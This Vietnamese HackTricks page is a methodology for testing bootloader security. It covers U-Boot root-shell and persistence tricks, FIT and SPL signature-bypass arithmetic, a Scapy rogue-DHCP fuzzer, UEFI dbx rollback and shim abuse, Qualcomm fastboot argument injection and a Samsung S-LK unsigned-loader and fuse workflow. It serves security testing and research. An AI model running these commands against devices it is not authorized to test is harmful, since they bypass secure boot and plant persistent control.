# <span class="translation-source-anchor" id="bootloader-testing"></span>Kiểm thử bootloader

{{#include ../../banners/hacktricks-training.md}}

Các bước sau được khuyến nghị khi sửa đổi cấu hình khởi động thiết bị và kiểm thử các bootloader như U-Boot và trình nạp thuộc lớp UEFI. Tập trung vào việc thực thi mã sớm, đánh giá các cơ chế bảo vệ chữ ký/chống quay lui và khai thác các đường khôi phục hoặc khởi động qua mạng.

Liên quan: Vượt qua secure boot của MediaTek bằng cách vá bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Các cách khai thác nhanh U-Boot và lạm dụng biến môi trường

1. Truy cập shell của trình thông dịch
   - Trong lúc khởi động, nhấn phím ngắt đã biết (thường là phím bất kỳ, 0, dấu cách hoặc một chuỗi “ma thuật” riêng của bo mạch) trước khi `bootcmd` thực thi để vào dấu nhắc lệnh U-Boot.<sup>[[1]](#references)</sup>

2. Kiểm tra trạng thái khởi động và các biến
   - Các lệnh hữu ích:
     - `printenv` (xuất toàn bộ môi trường)
     - `bdinfo` (thông tin bo mạch, địa chỉ bộ nhớ)
     - `help bootm; help booti; help bootz` (các phương thức khởi động kernel được hỗ trợ)
     - `help ext4load; help fatload; help tftpboot` (các trình nạp hiện có)

3. Sửa đổi tham số khởi động để mở shell root
   - Thêm `init=/bin/sh` để kernel mở shell thay vì chạy init thông thường:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Khởi động qua mạng từ máy chủ TFTP của bạn
   - Cấu hình mạng và tải kernel/ảnh FIT từ mạng LAN:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Lưu thay đổi lâu dài qua môi trường
   - Nếu bộ nhớ lưu môi trường không bị chống ghi, bạn có thể duy trì quyền kiểm soát:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Kiểm tra các biến như `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` có ảnh hưởng đến các đường dự phòng hay không. Giá trị cấu hình sai có thể cho phép ngắt quá trình khởi động nhiều lần để vào shell.

6. Kiểm tra các tính năng gỡ lỗi/không an toàn
   - Tìm các mục sau: `bootdelay` > 0, `autoboot` bị tắt, khả năng sử dụng không hạn chế `usb start; fatload usb 0:1 ...`, khả năng `loady`/`loads` qua cổng nối tiếp, `env import` từ phương tiện không đáng tin cậy và kernel/ramdisk được nạp mà không kiểm tra chữ ký.

7. Kiểm thử ảnh và xác minh U-Boot
   - Nếu nền tảng tuyên bố hỗ trợ secure boot/verified boot với ảnh FIT, hãy thử cả ảnh không có chữ ký lẫn ảnh đã bị can thiệp:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Không có `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` hoặc hành vi `verify=n` kiểu cũ thường cho phép khởi động các payload tùy ý.
   - Đừng chỉ dừng lại ở kết quả cho phép/từ chối đơn giản: nghiên cứu FIT gần đây cho thấy chính đường dẫn xác minh có thể là bề mặt tấn công trước khi xác thực. Kiểm thử âm dữ liệu FIT được lưu bên ngoài (`data-offset`, `data-position`, `data-size`), việc chọn cấu hình đã ký, `loadables` và xử lý overlay / `extra-conf`.
   - Nếu có cây mã nguồn tương ứng, `test/vboot/vboot_test.sh` là cách nhanh để tái hiện hành vi xác minh FIT trong U-Boot sandbox trước khi thử trên phần cứng thật.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` và các luồng khởi động bằng script
   - Trên các bản dựng U-Boot hiện đại, `bootcmd` thường chỉ là trình bao bọc quanh Standard Boot. Điều đó có nghĩa là phương tiện lưu trữ có thể ghi, PXE hoặc bộ nhớ flash SPI có thể trở thành ranh giới tin cậy thực sự, ngay cả khi môi trường hiển thị trông vô hại.
   - bootmeth `extlinux` tìm `extlinux/extlinux.conf` bên dưới `/` và `/boot`; bootmeth script tìm `boot.scr.uimg` trước rồi đến `boot.scr`. Khi khởi động qua mạng, tên tệp script có thể lấy từ `boot_script_dhcp`.
   - Các lệnh hữu ích để phân loại sự cố:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Các trường hợp lạm dụng cần kiểm thử: phương tiện USB/SD do kẻ tấn công kiểm soát được ưu tiên trước trong `boot_targets`, `/boot/extlinux/extlinux.conf` có thể ghi, máy chủ TFTP giả mạo cung cấp `boot.scr`, hoặc thực thi script từ SPI qua `script_offset_f`.
   - Nếu nền tảng dựa vào xác minh FIT, hãy bảo đảm cấu hình được ký ở cấp cấu hình chứ không chỉ ký từng ảnh riêng lẻ; `required-mode=all` an toàn hơn việc chấp nhận bất kỳ khóa bắt buộc đơn lẻ nào.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Dữ liệu FIT bên ngoài trong SPL bị sao chép trước khi xác minh

Khi tải FIT trong SPL, chữ ký cấu hình còn nguyên vẹn không khiến siêu dữ liệu của tải trọng bên ngoài trở nên an toàn. U-Boot loại `data-position`, `data-offset` và `data-size` khỏi các thuộc tính cấu hình được ký. Trong các đường dẫn `load_simple_fit()` bị ảnh hưởng, SPL lấy độ lệch nguồn và độ dài sao chép từ các trường đó, rồi gọi `info->read()` **trước khi** kiểm tra hàm băm của ảnh. Do đó, một FIT được tạo thủ công trên phương tiện khởi động có thể ghi đè RAM mà không cần giả mạo chữ ký. Thông thường, thuộc tính `load` đã ký cố định địa chỉ đích, vì vậy trước tiên hãy xác định liệu thao tác sao chép quá kích thước có thể chạm tới ngăn xếp hoặc dữ liệu điều khiển khác từ địa chỉ đó hay không.<sup>[[15]](#references)[[16]](#references)</sup>

Hãy lần theo bộ nạp thực tế và sơ đồ bộ nhớ của bo mạch thay vì mặc định rằng có thao tác đọc flash: bộ nạp RAM được minh họa đã đi tới `spl_ram_load_read()` và `memcpy()`. Tại vị trí gọi hàm, ghi lại `fit_offset` và mọi địa chỉ cơ sở FIT mà bộ đọc cộng thêm, độ dài khối của bộ nạp (`spl_get_bl_len(info)`), mọi căn chỉnh riêng của nhánh mã, `read_offset` và `size` truyền dữ liệu sau cùng, đích `src_ptr`, cùng vị trí lưu địa chỉ trả về. Kiểm tra xem vùng nguồn ánh xạ liên tục có bao phủ khoảng cách sao chép cần thiết hay không, liệu nó có chồng lấn với vùng đích không, và liệu các byte tại vị trí nguồn có thể cung cấp một con trỏ trỏ vào dữ liệu FIT do kẻ tấn công kiểm soát hay không. Kỹ thuật [ghi đè một phần địa chỉ trả về](../../binary-exploitation/stack-overflow/ret2win/) nói chung có thể áp dụng nếu con trỏ đầy đủ không đáp ứng được các ràng buộc căn chỉnh của bộ nạp.<sup>[[16]](#references)</sup>

Trong bản dựng thử nghiệm AST2600 32 bit của các nhà nghiên cứu, `src_ptr` là `0x80001000` và địa chỉ trả về được lưu của `memcpy` nằm tại `0x902ffe24`. Họ dùng một bản dựng upstream đã chỉnh sửa, tích hợp các trình trợ giúp căn chỉnh và bố trí ngăn xếp của OpenBMC: trình đọc RAM cộng thêm cơ sở FIT `0x10000`, còn các trình trợ giúp đó làm tròn độ lệch nguồn xuống theo `ARCH_DMA_MINALIGN` (64 byte). Một con trỏ little-endian hữu ích tại `0x902fffe4` và thao tác sao chép kết thúc sớm hơn một byte đã chỉ thay đổi ba byte thấp của địa chỉ trả về được lưu, giữ nguyên byte cao đã biết là 0. Ngược lại, bộ nạp RAM upstream dùng độ dài khối là một byte, vì vậy cách căn chỉnh 64 byte và biện pháp ghi đè một phần này không phải là yêu cầu chung của SPL. Hãy tính lại các địa chỉ, độ dài khối của bộ nạp và phạm vi sao chép cho từng bản dựng. Trong phép tính ban đầu bên dưới, `fit_offset` chỉ phần cộng thêm cơ sở FIT hiệu dụng của trình đọc RAM, không nhất thiết là đối số truyền cho `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Bản sửa ở upstream giới hạn cả `data-size` thô lẫn kích thước truyền đã **căn chỉnh theo khối** trước `info->read()`. Đường dẫn overlay truyền dung lượng thực tế của bộ đệm, trong khi các bên gọi khác dùng `CONFIG_SYS_BOOTM_LEN`, đây chỉ là giới hạn trên lỏng lẻo chứ không chứng minh rằng vùng đích còn đủ dung lượng bộ nhớ trống. Khi đánh giá một nhánh rẽ của nhà cung cấp, hãy xác minh các bước kiểm tra đó có tồn tại và so sánh phạm vi sao chép được phép với ngăn xếp SPL thực tế của bo mạch cùng các vùng bộ nhớ dành riêng.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Bề mặt tấn công khởi động mạng (DHCP/PXE) và máy chủ giả mạo

9. Kiểm thử fuzz các tham số PXE/DHCP
   - Cơ chế xử lý BOOTP/DHCP kiểu cũ của U-Boot từng gặp các vấn đề về an toàn bộ nhớ. Ví dụ, CVE‑2024‑42040 mô tả việc rò rỉ bộ nhớ qua các phản hồi DHCP được tạo có chủ đích, có thể làm lộ byte từ bộ nhớ U-Boot qua mạng.<sup>[[4]](#references)</sup> Kiểm tra các đường dẫn mã DHCP/PXE bằng những giá trị quá dài hoặc ở trường hợp biên (tùy chọn 67 bootfile-name, các tùy chọn của nhà cung cấp, trường file/servername) và theo dõi hiện tượng treo/rò rỉ.
   - Đoạn mã Scapy tối giản để kiểm tra áp lực lên các tham số khởi động trong quá trình khởi động mạng:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Ngoài ra, hãy xác minh xem các trường tên tệp PXE có được chuyển vào logic shell/bộ nạp mà không qua bước làm sạch khi được nối chuỗi với các tập lệnh cấp phát hệ điều hành hay không.

10. Kiểm thử chèn lệnh qua máy chủ DHCP giả mạo
   - Thiết lập dịch vụ DHCP/PXE giả mạo và thử chèn ký tự vào trường tên tệp hoặc tùy chọn để tiếp cận các trình thông dịch lệnh ở những giai đoạn sau của chuỗi khởi động. DHCP auxiliary của Metasploit, `dnsmasq` hoặc các tập lệnh Scapy tùy chỉnh đều phù hợp. Trước tiên, hãy đảm bảo cô lập mạng phòng thử nghiệm.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Các chế độ khôi phục ROM SoC có thể ghi đè quy trình khởi động thông thường

Nhiều SoC có chế độ "loader" của BootROM, chấp nhận mã qua USB/UART ngay cả khi ảnh flash không hợp lệ. Nếu các cầu chì secure-boot chưa được đốt, chế độ này có thể cho phép thực thi mã tùy ý từ rất sớm trong chuỗi khởi động.

- NXP i.MX (Chế độ tải xuống nối tiếp)
  - Công cụ: `uuu` (mfgtools3) hoặc `imx-usb-loader`.
  - Ví dụ: `imx-usb-loader u-boot.imx` để tải lên và chạy U-Boot tùy chỉnh từ RAM.
- Allwinner (FEL)
  - Công cụ: `sunxi-fel`.
  - Ví dụ: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` hoặc `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Công cụ: `rkdeveloptool`.
  - Ví dụ: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` để nạp một loader rồi tải lên U-Boot tùy chỉnh.

Đánh giá xem các eFuse/OTP của secure-boot trên thiết bị đã được đốt hay chưa. Nếu chưa, các chế độ tải xuống của BootROM thường bỏ qua mọi bước xác minh ở cấp cao hơn (U-Boot, kernel, rootfs) bằng cách thực thi trực tiếp payload giai đoạn đầu của bạn từ SRAM/DRAM.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Trình tải khởi động UEFI/PC: kiểm tra nhanh

11. Can thiệp ESP, quay lui phiên bản và kiểm thử đăng ký khóa
   - Gắn phân vùng hệ thống EFI (ESP) và kiểm tra các thành phần trình tải: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, đường dẫn logo của nhà cung cấp.
   - Khi có thể, hãy trích xuất trạng thái Secure Boot và các cơ sở dữ liệu khóa từ hệ điều hành:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Nếu nền tảng đang ở Chế độ thiết lập, chấp nhận đăng ký khóa chưa xác thực hoặc được xuất xưởng với Khóa nền tảng (PK) thử nghiệm/mặc định (nhóm PKfail), quản trị viên cục bộ hoặc kẻ tấn công có quyền tiếp cận vật lý có thể đăng ký KEK/db của riêng chúng và vẫn khiến Secure Boot hiển thị là “đã bật” trong khi khởi động các tệp nhị phân EFI tùy ý.<sup>[[3]](#references)</sup>
   - Thử khởi động bằng các thành phần khởi động đã bị hạ cấp hoặc có chữ ký nhưng được biết là dễ bị tấn công nếu danh sách thu hồi Secure Boot (dbx) chưa được cập nhật. Nếu nền tảng vẫn tin cậy các shim/trình quản lý khởi động cũ, bạn thường có thể tải kernel hoặc `grub.cfg` của mình từ ESP để tạo cơ chế tồn tại lâu dài.
   - Trên Windows, các máy đã vá vẫn có thể chấp nhận trình quản lý khởi động có chữ ký nhưng dễ bị tấn công nếu bên ký `Microsoft Windows Production PCA 2011` chưa bị loại khỏi `dbx` của chương trình cơ sở, như đã quan sát với BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Một cách vượt qua kiểu Baton Drop có thể đăng ký MOK của kẻ tấn công; sau đó, shim hợp lệ có thể tải tải trọng EFI được ký bằng khóa đó trong những lần khởi động sau.<sup>[[12]](#references)[[13]](#references)</sup> Việc thu hồi bên ký Windows cũ về sau không xóa MOK đã đăng ký, vì vậy đường tấn công dựa trên shim có thể tiếp tục tồn tại nếu shim đó vẫn được tin cậy.<sup>[[12]](#references)</sup>
   - Trước khi thử nghiệm đường quay lui phiên bản này trên máy UEFI được phép, hãy kiểm tra **trạng thái thu hồi thực tế của chương trình cơ sở**, chứ không chỉ lịch sử cập nhật Windows.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft cung cấp lệnh PowerShell chỉ đọc, cần quyền nâng cao này để kiểm tra bên ký năm 2011 trong `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` chỉ là dấu hiệu ban đầu: hãy xác nhận thành phần khởi động có chữ ký cụ thể và các mục thu hồi khác trong môi trường thử nghiệm có thể khôi phục.<sup>[[12]](#references)[[14]](#references)</sup> Bản cập nhật đang chờ xử lý trong registry hoặc chứng chỉ ký đã hết hạn không tương đương với việc thu hồi `dbx` đã hoàn tất.<sup>[[13]](#references)[[14]](#references)</sup>

12. Kiểm thử thu hồi shim / SBAT / dbx lỗi thời
   - Các shim cũ được Microsoft ký và các nhánh do nhà cung cấp phát triển vẫn có thể tạo thành đường tấn công bootkit kiểu BYOVD nếu danh sách thu hồi đã lỗi thời. Trong phòng thử nghiệm biệt lập, đặt một shim từng dễ bị tấn công lên ESP rồi thử nạp chuỗi `grubx64.efi` hoặc kernel của bạn.<sup>[[11]](#references)</sup>
   - Phân loại nhanh:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Nếu shim vẫn chạy dù nằm trong danh sách thu hồi, các bản cập nhật `dbx` của chương trình cơ sở/hệ điều hành đã lỗi thời hoặc hệ thống tin cậy một trình tải được phân nhánh chưa từng kế thừa các biện pháp bảo vệ SBAT từ phiên bản gốc.

13. Lỗi phân tích logo khởi động (nhóm LogoFAIL)
   - Một số chương trình cơ sở OEM/IBV dễ bị lỗi phân tích hình ảnh trong DXE, thành phần xử lý logo khởi động. Nếu kẻ tấn công có thể đặt một hình ảnh được tạo thủ công lên ESP theo đường dẫn riêng của nhà cung cấp (ví dụ: `\EFI\<vendor>\logo\*.bmp`) rồi khởi động lại, việc thực thi mã trong giai đoạn khởi động sớm có thể xảy ra ngay cả khi Secure Boot được bật. Kiểm tra xem nền tảng có chấp nhận logo do người dùng cung cấp hay không và các đường dẫn đó có thể ghi được từ hệ điều hành hay không.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Khoảng trống tin cậy trong Android/Qualcomm ABL + GBL (Android 16)

Trên các thiết bị Android 16 sử dụng ABL của Qualcomm để tải **Thư viện trình tải khởi động chung (GBL)**, hãy xác minh liệu ABL có **xác thực** ứng dụng UEFI được tải từ phân vùng `efisp` hay không. Nếu ABL chỉ kiểm tra sự **hiện diện** của ứng dụng UEFI mà không xác minh chữ ký, thì khả năng ghi vào `efisp` sẽ cho phép **thực thi mã chưa ký trước khi hệ điều hành khởi chạy** trong quá trình khởi động.<sup>[[6]](#references)[[7]](#references)</sup>

Các bước kiểm tra thực tế và đường khai thác:

- **nguyên thủy ghi efisp**: Bạn cần một cách ghi ứng dụng UEFI tùy chỉnh vào `efisp` (dịch vụ gốc/có đặc quyền, lỗi ứng dụng OEM, đường dẫn khôi phục/fastboot). Nếu không có cách này, lỗ hổng tải GBL không thể được khai thác trực tiếp.<sup>[[6]](#references)</sup>
- **chèn đối số fastboot OEM** (lỗi ABL): Một số bản dựng chấp nhận các token bổ sung trong `fastboot oem set-gpu-preemption` và nối chúng vào dòng lệnh kernel. Có thể dùng cách này để buộc SELinux ở chế độ permissive, cho phép ghi vào phân vùng được bảo vệ:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Nếu thiết bị đã được vá, lệnh phải từ chối các đối số bổ sung.<sup>[[5]](#references)[[6]](#references)</sup>
- **Mở khóa bootloader thông qua các cờ bền vững**: Payload ở giai đoạn khởi động có thể bật các cờ mở khóa bền vững (ví dụ: `is_unlocked=1`, `is_unlocked_critical=1`) để mô phỏng `fastboot oem unlock` mà không cần qua các bước kiểm soát máy chủ/phê duyệt của OEM. Trạng thái này được duy trì sau lần khởi động lại tiếp theo.<sup>[[6]](#references)</sup>

Ghi chú phòng thủ/đánh giá ban đầu:

- Xác nhận ABL có thực hiện xác minh chữ ký trên payload GBL/UEFI từ `efisp` hay không. Nếu không, hãy xem `efisp` là bề mặt duy trì truy cập có rủi ro cao.
- Theo dõi xem các trình xử lý fastboot OEM của ABL đã được vá để **xác thực số lượng đối số** và từ chối token bổ sung hay chưa.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Ghi đè callback tải xuống nén của Samsung S-LK và ghi fuse KEY2

PoC S-LK triển khai đường USB cục bộ này cho Exynos `s5e8825` và `s5e9925`; chỉ tên kiểu máy không đủ để xác định khả năng tương thích.<sup>[[17]](#references)</sup> Công cụ đưa một bộ nạp vào qua giao thức tải xuống Odin, tiếp tục xử lý dữ liệu đầu ra tải xuống nén cho đến khi có thể truy cập callback phản hồi USB, rồi thay callback đó bằng một con trỏ trỏ vào mã đã được đưa vào.<sup>[[19]](#references)</sup> Bộ phân giải của nó xác định callback, bố cục bộ đệm, các thủ tục I/O khối và vùng ánh xạ có quyền thực thi từ ảnh LK được cung cấp, đồng thời từ chối các bố cục không như mong đợi; tuy nhiên, nó không thể xác nhận thiết bị đang chạy đúng ảnh đó.<sup>[[18]](#references)</sup> Khác với đường tải xuống BootROM chưa ghi fuse, phương pháp này trước tiên giành được quyền thực thi mã bên trong bootloader đang chạy, rồi thay đổi trạng thái tin cậy của nó.<sup>[[19]](#references)[[21]](#references)</sup>

Dùng gói bootloader gốc khớp với thiết bị và PIT của thiết bị, cùng vật liệu ký mà `sign_bl.py` yêu cầu.<sup>[[20]](#references)</sup> Trình ký kiểm tra danh tính sản phẩm BL/PIT và kích thước phân vùng trước khi ghi các đầu ra đã ký lại.<sup>[[20]](#references)</sup> Hãy dựng công cụ ký lại Android bằng Rust của kho mã với Cargo trước khi dùng quy trình ký.<sup>[[17]](#references)</sup> Tập lệnh dựng gọi trình phân giải độ lệch và đóng gói bootloader cùng PIT cho bộ nạp; không dùng lại độ lệch hoặc gói từ một bản dựng khác.<sup>[[22]](#references)</sup> Khi có quyền truy cập libusb tới điện thoại ở chế độ Odin, quy trình được hướng dẫn như sau:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Bộ nạp xác thực gói và ánh xạ PIT, gọi dịch vụ OTP để ghi và kích hoạt Secure Boot KEY2, sau đó nạp các ảnh bootloader và PIT bằng các thủ tục I/O khối của LK, kèm theo kiểm tra hàm băm đọc lại.<sup>[[21]](#references)</sup> **Thao tác ghi fuse diễn ra trước khi nạp**: lỗi nạp sau đó có thể khiến trạng thái tin cậy bị thay đổi mà không có đầy đủ bộ ảnh khớp nhau.<sup>[[21]](#references)</sup> Hãy xem đây là thao tác chuỗi khởi động cần cân nhắc khả năng khôi phục, không phải cách mở khóa đa dụng cho các nền tảng Samsung khác.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Lưu ý về phần cứng

Hãy cẩn thận khi thao tác với bộ nhớ flash SPI/NAND trong giai đoạn khởi động sớm (ví dụ: nối đất các chân để bỏ qua thao tác đọc) và luôn tham khảo bảng dữ liệu của bộ nhớ flash. Chập mạch sai thời điểm có thể làm hỏng thiết bị hoặc bộ nạp.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Ghi chú và mẹo bổ sung

- Thử `env export -t ${loadaddr}` và `env import -t ${loadaddr}` để chuyển các khối dữ liệu môi trường giữa RAM và bộ nhớ lưu trữ; một số nền tảng cho phép nhập env từ phương tiện lưu trữ tháo rời mà không cần xác thực.
- Để duy trì truy cập trên các hệ thống dựa trên Linux khởi động qua `extlinux.conf`, thường chỉ cần sửa dòng `APPEND` (để chèn `init=/bin/sh` hoặc `rd.break`) trên phân vùng khởi động nếu không có bước kiểm tra chữ ký.
- Nếu mục tiêu sử dụng cập nhật hai phân vùng / A/B, hãy xem các kỹ thuật chống quay lui và mất đồng bộ phân vùng trong [tổng quan phân tích firmware](README.md) để không bỏ sót các lỗ hổng tin cậy chỉ ảnh hưởng đến trình cập nhật bên ngoài chính bộ nạp khởi động.
- Nếu userland cung cấp `fw_printenv/fw_setenv`, hãy xác minh `/etc/fw_env.config` khớp với vùng lưu trữ env thực tế. Các offset cấu hình sai có thể khiến bạn đọc/ghi nhầm vùng MTD.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Phương pháp kiểm thử bảo mật firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Phát hiện LogoFAIL: Mối nguy từ việc phân tích ảnh trong quá trình khởi động hệ thống](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Khóa nền tảng không đáng tin cậy làm suy yếu Secure Boot trong hệ sinh thái UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Thông tin chi tiết về CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Bị ngăn chặn trước: Mở khóa Xiaomi bằng hai chuỗi chưa được làm sạch](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Khai thác Qualcomm Snapdragon 8 Elite GBL cho phép kẻ tấn công mở khóa bộ nạp khởi động](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Kiến trúc Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Sửa lỗi truyền dữ liệu đầu vào không đáng tin cậy vào dòng lệnh kernel](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: Thêm bước kiểm tra cho lệnh set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Không thể khởi động: phá vỡ quá trình xác minh chữ ký FIT của U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Thông báo lỗ hổng VU#616257 - Bộ nạp khởi động shim UEFI được Microsoft ký có lỗ hổng cho phép vượt qua Secure Boot](https://kb.cert.org/vuls/id/616257)
- [12] [Bootkit UEFI BlackLotus: Huyền thoại đã được xác nhận](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: bootkit UEFI kiểu BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Cách quản lý các mục thu hồi của Windows Boot Manager khi thay đổi Secure Boot](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Bản vá U-Boot: Giới hạn kích thước dữ liệu bên ngoài trước khi đọc](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Lợi ích ẩn: Vượt qua xác minh chữ ký trong U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Tải mã chưa ký cho S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Bộ phân giải offset nền tảng S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Trình tải Odin và trình điều khiển cầu chì S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Quy trình ký bộ nạp khởi động và PIT của S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Tải trọng trình tải S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Tập lệnh xây dựng trình tải S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
